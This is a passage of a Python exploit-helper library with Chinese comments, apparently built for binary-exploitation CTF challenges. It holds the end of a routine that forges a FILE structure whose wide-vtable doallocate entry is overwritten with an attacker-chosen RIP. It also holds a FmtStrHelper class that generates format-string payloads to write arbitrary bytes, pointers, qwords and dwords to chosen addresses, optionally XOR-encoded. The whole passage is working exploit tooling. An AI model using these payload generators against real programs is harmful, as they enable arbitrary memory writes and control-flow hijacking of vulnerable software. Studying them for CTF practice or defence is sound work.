        # 3. 构造 Wide Vtable (劫持 doallocate)
        # _wide_data->_wide_vtable->doallocate (+0x68) = RIP
        payload += p64(RIP) * 0x10

        return payload


# ================= 格式化字符串助手 =================


class FmtStrHelper:
    def __init__(self, offset, arch="amd64", align_bytes=None):
        """
        offset: 格式化字符串偏移
        arch: 架构 ('amd64'/64 或 'i386'/32)
        align_bytes: (可选) 手动指定对齐长度。如果不指定，64位默认为16，32位默认为8
        """
        self.offset = offset

        # 1. 根据 arch 设置字长和打包函数
        if str(arch) == "64" or arch == "amd64":
            self.word_size = 8
            self.pack = p64
            self.default_align = 16
        elif str(arch) == "32" or arch == "i386":
            self.word_size = 4
            self.pack = p32
            self.default_align = 8
        else:
            raise ValueError(f"Unsupported Architecture: {arch}")

        self.align_size = align_bytes if align_bytes else self.default_align

    def write_byte(self, addr, value, key=None):
        """生成写入 1 个字节的 payload"""
        # %c%hhn 逻辑
        val_str = f"%{value}c" if value > 0 else ""

        # 2. 真正用到 arch 的地方：
        # 使用 self.align_size 进行对齐 (而不是写死 16)
        # 使用 self.pack(addr) 打包地址 (而不是依赖全局 context)
        fmt_part = f"{val_str}%{self.offset}$hhn".encode().ljust(self.align_size, b"A")
        addr_part = self.pack(addr)

        payload = fmt_part + addr_part

        # 处理 Key
        if key is not None:
            real_payload = xor(key, payload)
            new_key = payload + key[len(payload) :]
            return real_payload, new_key

        return payload

    def write_ptr(self, addr, value, key=None):
        """
        [智能写入指针]
        根据 arch 自动决定是写 8 字节 (Qword) 还是 4 字节 (Dword)。
        替代原来的 write_qword。
        """
        payloads = []
        curr_key = key

        # 3. 真正用到 arch 的地方：
        # 根据 word_size 循环 (64位循环8次，32位循环4次)
        for i in range(self.word_size):
            part = value & 0xFF
            value = value >> 8

            if curr_key is not None:
                p, curr_key = self.write_byte(addr + i, part, curr_key)
                payloads.append(p)
            else:
                p = self.write_byte(addr + i, part)
                payloads.append(p)

        if key is not None:
            return payloads, curr_key
        return payloads

    # 保留旧名称兼容，强制写8字节
    def write_qword(self, addr, value, key=None):
        return self._write_fixed_len(addr, value, 8, key)

    # 强制写4字节
    def write_dword(self, addr, value, key=None):
        return self._write_fixed_len(addr, value, 4, key)

    def _write_fixed_len(self, addr, value, length, key):
        payloads = []
        curr_key = key
        for i in range(length):
            part = value & 0xFF
            value = value >> 8
            if curr_key is not None:
                p, curr_key = self.write_byte(addr + i, part, curr_key)
                payloads.append(p)
            else:
                p = self.write_byte(addr + i, part)
                payloads.append(p)

        if key is not None:
            return payloads, curr_key
        return payloads



 
